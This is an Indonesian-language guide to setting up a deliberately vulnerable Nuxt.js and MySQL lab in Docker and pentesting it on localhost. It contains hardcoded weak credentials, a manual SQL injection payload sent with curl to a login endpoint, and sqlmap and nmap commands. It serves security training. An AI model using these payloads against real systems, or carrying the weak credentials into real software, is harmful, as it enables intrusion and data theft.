# Panduan Hackable Pentest

## 1. Persiapan

Sebelum memulai, pastikan Anda memiliki:
- Node.js (disarankan versi terbaru LTS)
- Docker dan Docker Compose
- MySQL
- Nmap dan alat pentesting lainnya

## 2. Instalasi dan Konfigurasi

### 2.1. Inisialisasi Proyek Nuxt
```sh
npx nuxi init hackable-nuxt
cd hackable-nuxt
npm install
npm install mysql2
```

### 2.2. Buat File `docker-compose.yml`
```yaml
version: "3.8"

services:
  nuxt:
    build: .
    ports:
      - "3000:3000"
    volumes:
      - .:/app
      - /app/node_modules
    depends_on:
      - mysql
    environment:
      DATABASE_HOST: mysql
      DATABASE_USER: root
      DATABASE_PASSWORD: password
      DATABASE_NAME: hackable_db

  mysql:
    image: mysql:8
    restart: always
    environment:
      MYSQL_ROOT_PASSWORD: password
      MYSQL_DATABASE: hackable_db
    ports:
      - "3306:3306"
    volumes:
      - mysql_data:/var/lib/mysql
      - ./init.sql:/docker-entrypoint-initdb.d/init.sql

volumes:
  mysql_data:
```

### 2.3. Buat File `init.sql`
```sql
CREATE DATABASE IF NOT EXISTS hackable_db;
USE hackable_db;

CREATE TABLE IF NOT EXISTS users (
    id INT AUTO_INCREMENT PRIMARY KEY,
    username VARCHAR(255) NOT NULL,
    password VARCHAR(255) NOT NULL
);

INSERT INTO users (username, password) VALUES ('admin', 'password123');

CREATE TABLE IF NOT EXISTS comments (
    id INT AUTO_INCREMENT PRIMARY KEY,
    comment TEXT NOT NULL
);
```

### 2.4. Jalankan Docker Compose
```sh
docker-compose up -d --build
```

## 3. Pentesting Hackable Nuxt

### 3.1. Nmap Scan
Gunakan Nmap untuk memindai port terbuka:
```sh
nmap -p 3000,3306 localhost
```

### 3.2. SQL Injection (Manual)
Uji SQL Injection pada endpoint login:
```sh
curl -X POST http://localhost:3000/api/login -d "username=admin' -- -&password=test"
```

### 3.3. Exploit dengan SQLMap
Gunakan SQLMap untuk otomatisasi SQL Injection:
```sh
sqlmap -u "http://localhost:3000/api/login" --data="username=admin&password=test" --dbs
```

### 3.4. Network Traffic Analysis
Gunakan Wireshark atau tcpdump untuk menganalisis lalu lintas jaringan:
```sh
tcpdump -i any port 3000
```

## 4. Kesimpulan
Hackable Nuxt adalah platform yang dapat digunakan untuk menguji keamanan aplikasi berbasis Nuxt.js. Pastikan untuk selalu mengikuti prinsip keamanan yang baik untuk mencegah eksploitasi.